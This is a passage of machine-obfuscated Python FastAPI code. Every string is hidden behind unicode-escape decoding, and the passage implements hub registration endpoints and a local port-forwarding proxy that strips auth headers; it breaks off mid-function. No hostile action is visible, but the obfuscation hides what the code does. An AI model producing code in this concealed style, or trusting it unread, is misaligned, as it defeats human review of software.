    O0_var_1855 = getattr(O0_var_1854, codecs.decode('\\u0073\\u0074\\u006f\\u0072\\u0065', 'unicode_escape'), None) if O0_var_1854 is not None else None
    if O0_var_1855 is None:
        return False
    O0_var_1856 = getattr(O0_var_1853, codecs.decode('\\u0068\\u0075\\u0062\\u005f\\u0072\\u0065\\u0067\\u0069\\u0073\\u0074\\u0072\\u0061\\u0072', 'unicode_escape'), None)
    O0_var_1857 = O0_var_1856.list() if O0_var_1856 is not None else []
    return O0_var_1855.save_hubregs([{codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape'): O0_var_1858[codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape')], codecs.decode('\\u006b\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): O0_var_1858[codecs.decode('\\u006b\\u006e\\u0061\\u006d\\u0065', 'unicode_escape')], codecs.decode('\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape'): O0_var_1858.get(codecs.decode('\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape')) or [], codecs.decode('\\u0067\\u0072\\u006f\\u0075\\u0070', 'unicode_escape'): (O0_var_1858.get(codecs.decode('\\u0067\\u0072\\u006f\\u0075\\u0070', 'unicode_escape')) or codecs.decode('', 'unicode_escape')).strip().lower()} for O0_var_1858 in O0_var_1857])

@app.get(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0068\\u0075\\u0062', 'unicode_escape'))
async def O0_fn_63(request: Request):
    O0_var_1859 = getattr(request.app.state, codecs.decode('\\u0068\\u0075\\u0062\\u005f\\u0072\\u0065\\u0067\\u0069\\u0073\\u0074\\u0072\\u0061\\u0072', 'unicode_escape'), None)
    O0_var_1860 = getattr(request.app.state, codecs.decode('\\u0068\\u0075\\u0062\\u005f\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u005f\\u006d\\u0061\\u006e\\u0061\\u0067\\u0065\\u0072', 'unicode_escape'), None)
    O0_var_1861 = O0_var_1859.list() if O0_var_1859 is not None else []
    if O0_var_1859 is None and O0_var_1860 is None:
        return {codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u006f\\u006b', 'unicode_escape'), codecs.decode('\\u0065\\u006e\\u0061\\u0062\\u006c\\u0065\\u0064', 'unicode_escape'): False, codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'): codecs.decode('\\u65e0\\u0020\\u0068\\u0075\\u0062\\u0020\\u6ce8\\u518c\\u0020\\u0028\\u004b\\u004d\\u004f\\u0044\\u0045\\u003d\\u0033\\u0020\\u6216\\u0020\\u0050\\u004f\\u0053\\u0054\\u0020\\u002f\\u0061\\u0070\\u0069\\u002f\\u0068\\u0075\\u0062\\u0020\\u52a8\\u6001\\u6ce8\\u518c\\u0029', 'unicode_escape')}
    return {codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u006f\\u006b', 'unicode_escape'), codecs.decode('\\u0065\\u006e\\u0061\\u0062\\u006c\\u0065\\u0064', 'unicode_escape'): bool(O0_var_1861), codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c', 'unicode_escape'): O0_var_1860.snapshot() if O0_var_1860 is not None else None, codecs.decode('\\u0072\\u0065\\u0067\\u0069\\u0073\\u0074\\u0072\\u0061\\u0074\\u0069\\u006f\\u006e\\u0073', 'unicode_escape'): O0_var_1861}

@app.post(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0068\\u0075\\u0062', 'unicode_escape'))
async def O0_fn_64(request: Request, payload: HubRegisterRequest=Body(...)):
    O0_var_1862 = getattr(request.app.state, codecs.decode('\\u0068\\u0075\\u0062\\u005f\\u0072\\u0065\\u0067\\u0069\\u0073\\u0074\\u0072\\u0061\\u0072', 'unicode_escape'), None)
    if O0_var_1862 is None:
        return JSONResponse(status_code=500, content={codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u0070\\u0065\\u0072\\u0073\\u0069\\u0073\\u0074\\u0065\\u0064', 'unicode_escape'): False, codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'): codecs.decode('\\u0068\\u0075\\u0062\\u0020\\u0072\\u0065\\u0067\\u0069\\u0073\\u0074\\u0072\\u0061\\u0072\\u0020\\u672a\\u521d\\u59cb\\u5316', 'unicode_escape')})
    O0_var_1863 = O0_fn_46(payload.hub)
    if not O0_var_1863.lower().startswith((codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u003a\\u002f\\u002f', 'unicode_escape'), codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f', 'unicode_escape'))):
        return JSONResponse(status_code=422, content={codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u0063\\u006f\\u0064\\u0065', 'unicode_escape'): codecs.decode('\\u0069\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u005f\\u0068\\u0075\\u0062', 'unicode_escape'), codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'): codecs.decode('\\u0068\\u0075\\u0062\\u0020\\u5fc5\\u987b\\u4ee5\\u0020\\u0068\\u0074\\u0074\\u0070\\u003a\\u002f\\u002f\\u0020\\u6216\\u0020\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u0020\\u5f00\\u5934', 'unicode_escape')})
    O0_var_1864 = O0_fn_45(payload.group)
    if O0_var_1864:
        return JSONResponse(status_code=422, content={codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u0063\\u006f\\u0064\\u0065', 'unicode_escape'): codecs.decode('\\u0069\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u005f\\u0067\\u0072\\u006f\\u0075\\u0070', 'unicode_escape'), codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'): O0_var_1864})
    O0_var_1865, O0_var_1866, O0_var_1867 = O0_var_1862.register(O0_var_1863, payload.kname, ports=payload.ports or [], source=codecs.decode('\\u0064\\u0079\\u006e\\u0061\\u006d\\u0069\\u0063', 'unicode_escape'), wait_timeout=15.0, group=(payload.group or codecs.decode('', 'unicode_escape')).strip().lower())
    if O0_var_1866 is None or O0_var_1866 == codecs.decode('\\u0075\\u006e\\u0072\\u0065\\u0061\\u0063\\u0068\\u0061\\u0062\\u006c\\u0065', 'unicode_escape'):
        if payload.ports:
            O0_fn_68(codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape'), payload.ports)
            _persist_proxyports(request.app.state)
    if O0_var_1866 is None:
        O0_var_1868 = _persist_hubregs(request.app.state)
        return {codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u006f\\u006b', 'unicode_escape'), codecs.decode('\\u0070\\u0065\\u0072\\u0073\\u0069\\u0073\\u0074\\u0065\\u0064', 'unicode_escape'): O0_var_1868, codecs.decode('\\u0072\\u0065\\u0067\\u0069\\u0073\\u0074\\u0072\\u0061\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): O0_var_1865}
    if O0_var_1866 == codecs.decode('\\u0075\\u006e\\u0072\\u0065\\u0061\\u0063\\u0068\\u0061\\u0062\\u006c\\u0065', 'unicode_escape'):
        O0_var_1868 = _persist_hubregs(request.app.state)
        return JSONResponse(status_code=500, content={codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u0070\\u0065\\u0072\\u0073\\u0069\\u0073\\u0074\\u0065\\u0064', 'unicode_escape'): O0_var_1868, codecs.decode('\\u0063\\u006f\\u0064\\u0065', 'unicode_escape'): O0_var_1866, codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'): O0_var_1867, codecs.decode('\\u0072\\u0065\\u0067\\u0069\\u0073\\u0074\\u0072\\u0061\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): O0_var_1865})
    O0_var_1869 = 409 if O0_var_1866 in (codecs.decode('\\u006e\\u0061\\u006d\\u0065\\u005f\\u0074\\u0061\\u006b\\u0065\\u006e', 'unicode_escape'), codecs.decode('\\u0066\\u0075\\u006c\\u006c', 'unicode_escape')) else 422
    return JSONResponse(status_code=O0_var_1869, content={codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u0070\\u0065\\u0072\\u0073\\u0069\\u0073\\u0074\\u0065\\u0064', 'unicode_escape'): False, codecs.decode('\\u0063\\u006f\\u0064\\u0065', 'unicode_escape'): O0_var_1866, codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'): O0_var_1867, codecs.decode('\\u0072\\u0065\\u0067\\u0069\\u0073\\u0074\\u0072\\u0061\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): O0_var_1865})

@app.delete(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0068\\u0075\\u0062', 'unicode_escape'))
async def O0_fn_65(request: Request, payload: HubDeleteRequest=Body(...)):
    O0_var_1870 = getattr(request.app.state, codecs.decode('\\u0068\\u0075\\u0062\\u005f\\u0072\\u0065\\u0067\\u0069\\u0073\\u0074\\u0072\\u0061\\u0072', 'unicode_escape'), None)
    if O0_var_1870 is None:
        return JSONResponse(status_code=404, content={codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'): codecs.decode('\\u65e0\\u0020\\u0068\\u0075\\u0062\\u0020\\u6ce8\\u518c', 'unicode_escape')})
    O0_var_1871 = O0_var_1870.unregister(payload.kname)
    if O0_var_1871 is None:
        return JSONResponse(status_code=404, content={codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'): codecs.decode('\\u004b\\u004e\\u0041\\u004d\\u0045\\u0020', 'unicode_escape') + str(payload.kname) + codecs.decode('\\u0020\\u672a\\u6ce8\\u518c', 'unicode_escape')})
    O0_var_1872 = _persist_hubregs(request.app.state)
    return {codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u006f\\u006b', 'unicode_escape'), codecs.decode('\\u0070\\u0065\\u0072\\u0073\\u0069\\u0073\\u0074\\u0065\\u0064', 'unicode_escape'): O0_var_1872, codecs.decode('\\u0072\\u0065\\u006d\\u006f\\u0076\\u0065\\u0064', 'unicode_escape'): O0_var_1871}
_PROXY_STRIPPED_AUTH_HEADERS = (codecs.decode('\\u0078\\u002d\\u006e\\u006f\\u006e\\u0063\\u0065', 'unicode_escape'), codecs.decode('\\u0078\\u002d\\u0074\\u0069\\u006d\\u0065\\u0073\\u0074\\u0061\\u006d\\u0070', 'unicode_escape'), codecs.decode('\\u0078\\u002d\\u0061\\u0075\\u0074\\u0068\\u002d\\u0074\\u006f\\u006b\\u0065\\u006e', 'unicode_escape'), codecs.decode('\\u0078\\u002d\\u0061\\u0065\\u0073\\u002d\\u0065\\u006e\\u0063\\u0072\\u0079\\u0070\\u0074\\u0065\\u0064', 'unicode_escape'), codecs.decode('\\u0078\\u002d\\u0065\\u006e\\u0063\\u0072\\u0079\\u0070\\u0074\\u0065\\u0064', 'unicode_escape'), codecs.decode('\\u0078\\u002d\\u0061\\u0067\\u0065\\u006e\\u0074\\u002d\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'))
_PROXY_METHODS = [codecs.decode('\\u0047\\u0045\\u0054', 'unicode_escape'), codecs.decode('\\u0050\\u004f\\u0053\\u0054', 'unicode_escape'), codecs.decode('\\u0050\\u0055\\u0054', 'unicode_escape'), codecs.decode('\\u0044\\u0045\\u004c\\u0045\\u0054\\u0045', 'unicode_escape'), codecs.decode('\\u0050\\u0041\\u0054\\u0043\\u0048', 'unicode_escape'), codecs.decode('\\u0048\\u0045\\u0041\\u0044', 'unicode_escape'), codecs.decode('\\u004f\\u0050\\u0054\\u0049\\u004f\\u004e\\u0053', 'unicode_escape')]
PROXY_GROUP_HUB = codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape')
PROXY_GROUP_LOCAL = codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape')
_PROXY_RUNTIME_PORTS_LOCK = threading.Lock()
_PROXY_RUNTIME_PORTS = {PROXY_GROUP_HUB: set(), PROXY_GROUP_LOCAL: set()}

def _proxy_env_ports(group):
    return {codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape'): Config.KHUB_PORTS, codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape'): Config.KPROXY_PORTS}.get(group, ())

def O0_fn_66(group) -> list:
    with _PROXY_RUNTIME_PORTS_LOCK:
        return sorted(set(_proxy_env_ports(group)) | _PROXY_RUNTIME_PORTS.get(group, set()))

def _clean_port_list(ports) -> set:
    O0_var_1873 = set()
    for O0_var_1874 in ports or []:
        if isinstance(O0_var_1874, bool):
            continue
        try:
            O0_var_1875 = int(O0_var_1874)
        except (TypeError, ValueError):
            continue
        if 1 <= O0_var_1875 <= 65535:
            O0_var_1873.add(O0_var_1875)
    return O0_var_1873

def O0_fn_67(group, ports) -> None:
    O0_var_1876 = _clean_port_list(ports)
    with _PROXY_RUNTIME_PORTS_LOCK:
        _PROXY_RUNTIME_PORTS.setdefault(group, set())
        _PROXY_RUNTIME_PORTS[group].clear()
        _PROXY_RUNTIME_PORTS[group].update(O0_var_1876)

def O0_fn_68(group, ports) -> None:
    O0_var_1877 = _clean_port_list(ports)
    if not O0_var_1877:
        return
    with _PROXY_RUNTIME_PORTS_LOCK:
        _PROXY_RUNTIME_PORTS.setdefault(group, set()).update(O0_var_1877)

def _persist_proxyports(O0_var_1878) -> bool:
    O0_var_1879 = getattr(O0_var_1878, codecs.decode('\\u0074\\u0061\\u0073\\u006b\\u005f\\u006d\\u0061\\u006e\\u0061\\u0067\\u0065\\u0072', 'unicode_escape'), None)
    O0_var_1880 = getattr(O0_var_1879, codecs.decode('\\u0073\\u0074\\u006f\\u0072\\u0065', 'unicode_escape'), None) if O0_var_1879 is not None else None
    if O0_var_1880 is None:
        return False
    return O0_var_1880.save_proxyports({codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape'): O0_fn_69(codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape')), codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape'): O0_fn_69(codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape'))})

def O0_fn_69(group) -> list:
    with _PROXY_RUNTIME_PORTS_LOCK:
        return sorted(_PROXY_RUNTIME_PORTS.get(group, set()))

def _proxy_error_response(O0_var_1881):
    O0_var_1882 = {codecs.decode('\\u0070\\u006f\\u0072\\u0074\\u005f\\u006e\\u006f\\u0074\\u005f\\u0061\\u006c\\u006c\\u006f\\u0077\\u0065\\u0064', 'unicode_escape'): 403, codecs.decode('\\u0062\\u006f\\u0064\\u0079\\u005f\\u0074\\u006f\\u006f\\u005f\\u006c\\u0061\\u0072\\u0067\\u0065', 'unicode_escape'): 413}.get(O0_var_1881.code, 502)
    return JSONResponse(status_code=O0_var_1882, content={codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u0063\\u006f\\u0064\\u0065', 'unicode_escape'): O0_var_1881.code, codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'): O0_var_1881.message})

@app.get(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0070\\u0072\\u006f\\u0078\\u0079\\u002f\\u0063\\u006f\\u006e\\u0066\\u0069\\u0067', 'unicode_escape'))
async def O0_fn_70(request: Request):
    O0_var_1883 = getattr(request.app.state, codecs.decode('\\u0074\\u0061\\u0073\\u006b\\u005f\\u006d\\u0061\\u006e\\u0061\\u0067\\u0065\\u0072', 'unicode_escape'), None)
    O0_var_1884 = getattr(O0_var_1883, codecs.decode('\\u0073\\u0074\\u006f\\u0072\\u0065', 'unicode_escape'), None) if O0_var_1883 is not None else None
    O0_var_1885 = bool(O0_var_1884 is not None and getattr(O0_var_1884, codecs.decode('\\u0065\\u006e\\u0061\\u0062\\u006c\\u0065\\u0064', 'unicode_escape'), False) and (not getattr(O0_var_1884, codecs.decode('\\u006c\\u006f\\u0063\\u006b\\u0065\\u0064', 'unicode_escape'), False)))
    return {codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u006f\\u006b', 'unicode_escape'), codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape'): {codecs.decode('\\u0065\\u006e\\u0076\\u005f\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape'): sorted(set(Config.KHUB_PORTS)), codecs.decode('\\u0072\\u0075\\u006e\\u0074\\u0069\\u006d\\u0065\\u005f\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape'): O0_fn_69(codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape')), codecs.decode('\\u0065\\u0066\\u0066\\u0065\\u0063\\u0074\\u0069\\u0076\\u0065\\u005f\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape'): O0_fn_66(codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape'))}, codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape'): {codecs.decode('\\u0065\\u006e\\u0076\\u005f\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape'): sorted(set(Config.KPROXY_PORTS)), codecs.decode('\\u0072\\u0075\\u006e\\u0074\\u0069\\u006d\\u0065\\u005f\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape'): O0_fn_69(codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape')), codecs.decode('\\u0065\\u0066\\u0066\\u0065\\u0063\\u0074\\u0069\\u0076\\u0065\\u005f\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape'): O0_fn_66(codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape'))}, codecs.decode('\\u006b\\u0073\\u0074\\u006f\\u0072\\u0065\\u005f\\u0065\\u006e\\u0061\\u0062\\u006c\\u0065\\u0064', 'unicode_escape'): O0_var_1885}

@app.post(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0070\\u0072\\u006f\\u0078\\u0079\\u002f\\u0063\\u006f\\u006e\\u0066\\u0069\\u0067', 'unicode_escape'))
async def O0_fn_71(request: Request, payload: dict=Body(...)):
    if not isinstance(payload, dict):
        return JSONResponse(status_code=422, content={codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u0063\\u006f\\u0064\\u0065', 'unicode_escape'): codecs.decode('\\u0069\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u005f\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape'), codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'): codecs.decode('\\u0070\\u006f\\u0072\\u0074\\u0073\\u0020\\u5fc5\\u987b\\u4e3a\\u7aef\\u53e3\\u6570\\u7ec4\\u002c\\u0020\\u5982\\u0020\\u007b\\u0022\\u0070\\u006f\\u0072\\u0074\\u0073\\u0022\\u003a\\u005b\\u0037\\u0037\\u0038\\u0038\\u002c\\u0039\\u0030\\u0039\\u0030\\u005d\\u007d', 'unicode_escape')})
    O0_var_1886 = payload.get(codecs.decode('\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape'))
    O0_var_1887 = payload.get(codecs.decode('\\u0073\\u0063\\u006f\\u0070\\u0065', 'unicode_escape'), PROXY_GROUP_LOCAL)
    if O0_var_1887 not in (PROXY_GROUP_HUB, PROXY_GROUP_LOCAL):
        return JSONResponse(status_code=422, content={codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u0063\\u006f\\u0064\\u0065', 'unicode_escape'): codecs.decode('\\u0069\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u005f\\u0073\\u0063\\u006f\\u0070\\u0065', 'unicode_escape'), codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0063\\u006f\\u0070\\u0065\\u0020\\u5fc5\\u987b\\u4e3a\\u0020\\u0022\\u006c\\u006f\\u0063\\u0061\\u006c\\u0022\\u0020\\u6216\\u0020\\u0022\\u0068\\u0075\\u0062\\u0022', 'unicode_escape')})
    if not isinstance(O0_var_1886, list):
        return JSONResponse(status_code=422, content={codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u0063\\u006f\\u0064\\u0065', 'unicode_escape'): codecs.decode('\\u0069\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u005f\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape'), codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'): codecs.decode('\\u0070\\u006f\\u0072\\u0074\\u0073\\u0020\\u5fc5\\u987b\\u4e3a\\u7aef\\u53e3\\u6570\\u7ec4\\u002c\\u0020\\u5982\\u0020\\u007b\\u0022\\u0070\\u006f\\u0072\\u0074\\u0073\\u0022\\u003a\\u005b\\u0037\\u0037\\u0038\\u0038\\u002c\\u0039\\u0030\\u0039\\u0030\\u005d\\u007d', 'unicode_escape')})
    O0_fn_67(O0_var_1887, O0_var_1886)
    O0_var_1888 = _persist_proxyports(request.app.state)
    return {codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u006f\\u006b', 'unicode_escape'), codecs.decode('\\u0070\\u0065\\u0072\\u0073\\u0069\\u0073\\u0074\\u0065\\u0064', 'unicode_escape'): O0_var_1888, codecs.decode('\\u0073\\u0063\\u006f\\u0070\\u0065', 'unicode_escape'): O0_var_1887, codecs.decode('\\u0072\\u0075\\u006e\\u0074\\u0069\\u006d\\u0065\\u005f\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape'): O0_fn_69(O0_var_1887), codecs.decode('\\u0065\\u0066\\u0066\\u0065\\u0063\\u0074\\u0069\\u0076\\u0065\\u005f\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape'): O0_fn_66(O0_var_1887)}

@app.delete(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0070\\u0072\\u006f\\u0078\\u0079\\u002f\\u0063\\u006f\\u006e\\u0066\\u0069\\u0067', 'unicode_escape'))
async def O0_fn_72(request: Request, scope: str=codecs.decode('', 'unicode_escape')):
    if scope and scope not in (PROXY_GROUP_HUB, PROXY_GROUP_LOCAL):
        return JSONResponse(status_code=422, content={codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u0063\\u006f\\u0064\\u0065', 'unicode_escape'): codecs.decode('\\u0069\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u005f\\u0073\\u0063\\u006f\\u0070\\u0065', 'unicode_escape'), codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0063\\u006f\\u0070\\u0065\\u0020\\u5fc5\\u987b\\u4e3a\\u0020\\u0022\\u006c\\u006f\\u0063\\u0061\\u006c\\u0022\\u0020\\u6216\\u0020\\u0022\\u0068\\u0075\\u0062\\u0022', 'unicode_escape')})
    O0_var_1889 = [scope] if scope else [PROXY_GROUP_HUB, PROXY_GROUP_LOCAL]
    for O0_var_1890 in O0_var_1889:
        O0_fn_67(O0_var_1890, [])
    O0_var_1891 = _persist_proxyports(request.app.state)
    return {codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u006f\\u006b', 'unicode_escape'), codecs.decode('\\u0070\\u0065\\u0072\\u0073\\u0069\\u0073\\u0074\\u0065\\u0064', 'unicode_escape'): O0_var_1891, codecs.decode('\\u0073\\u0063\\u006f\\u0070\\u0065', 'unicode_escape'): scope or codecs.decode('\\u0061\\u006c\\u006c', 'unicode_escape'), codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape'): {codecs.decode('\\u0072\\u0075\\u006e\\u0074\\u0069\\u006d\\u0065\\u005f\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape'): O0_fn_69(codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape')), codecs.decode('\\u0065\\u0066\\u0066\\u0065\\u0063\\u0074\\u0069\\u0076\\u0065\\u005f\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape'): O0_fn_66(codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape'))}, codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape'): {codecs.decode('\\u0072\\u0075\\u006e\\u0074\\u0069\\u006d\\u0065\\u005f\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape'): O0_fn_69(codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape')), codecs.decode('\\u0065\\u0066\\u0066\\u0065\\u0063\\u0074\\u0069\\u0076\\u0065\\u005f\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape'): O0_fn_66(codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape'))}}

@app.api_route(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0070\\u0072\\u006f\\u0078\\u0079\\u002f\\u007b\\u0070\\u006f\\u0072\\u0074\\u007d', 'unicode_escape'), methods=_PROXY_METHODS)
@app.api_route(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0070\\u0072\\u006f\\u0078\\u0079\\u002f\\u007b\\u0070\\u006f\\u0072\\u0074\\u007d\\u002f\\u007b\\u0072\\u0065\\u0073\\u0074\\u003a\\u0070\\u0061\\u0074\\u0068\\u007d', 'unicode_escape'), methods=_PROXY_METHODS)
async def O0_fn_73(request: Request, port: str, rest: str=codecs.decode('', 'unicode_escape')):
    try:
        O0_var_1892 = int(port)
        if not 1 <= O0_var_1892 <= 65535:
            raise ValueError(port)
    except ValueError:
        return JSONResponse(status_code=404, content={codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u0063\\u006f\\u0064\\u0065', 'unicode_escape'): codecs.decode('\\u0069\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u005f\\u0070\\u006f\\u0072\\u0074', 'unicode_escape'), codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'): codecs.decode('\\u7aef\\u53e3\\u5fc5\\u987b\\u4e3a\\u0020\\u0031\\u002d\\u0036\\u0035\\u0035\\u0033\\u0035\\u0020\\u7684\\u6574\\u6570\\u003a\\u0020\\u0025\\u0072', 'unicode_escape') % port})
    O0_var_1893 = await request.body()
    O0_var_1894 = dict(request.headers)
    for O0_var_1895 in _PROXY_STRIPPED_AUTH_HEADERS:
        O0_var_1894.pop(O0_var_1895, None)
    O0_var_1896 = request.client.host if request.client else None
    O0_var_1897 = getattr(request.app.state, codecs.decode('\\u006c\\u006f\\u006f\\u0070\\u0062\\u0061\\u0063\\u006b\\u005f\\u0073\\u0065\\u0073\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'), None)
    if O0_var_1897 is None or O0_var_1897.closed:
        O0_var_1897 = aiohttp.ClientSession(auto_decompress=False)
        request.app.state.loopback_session = O0_var_1897
    try:
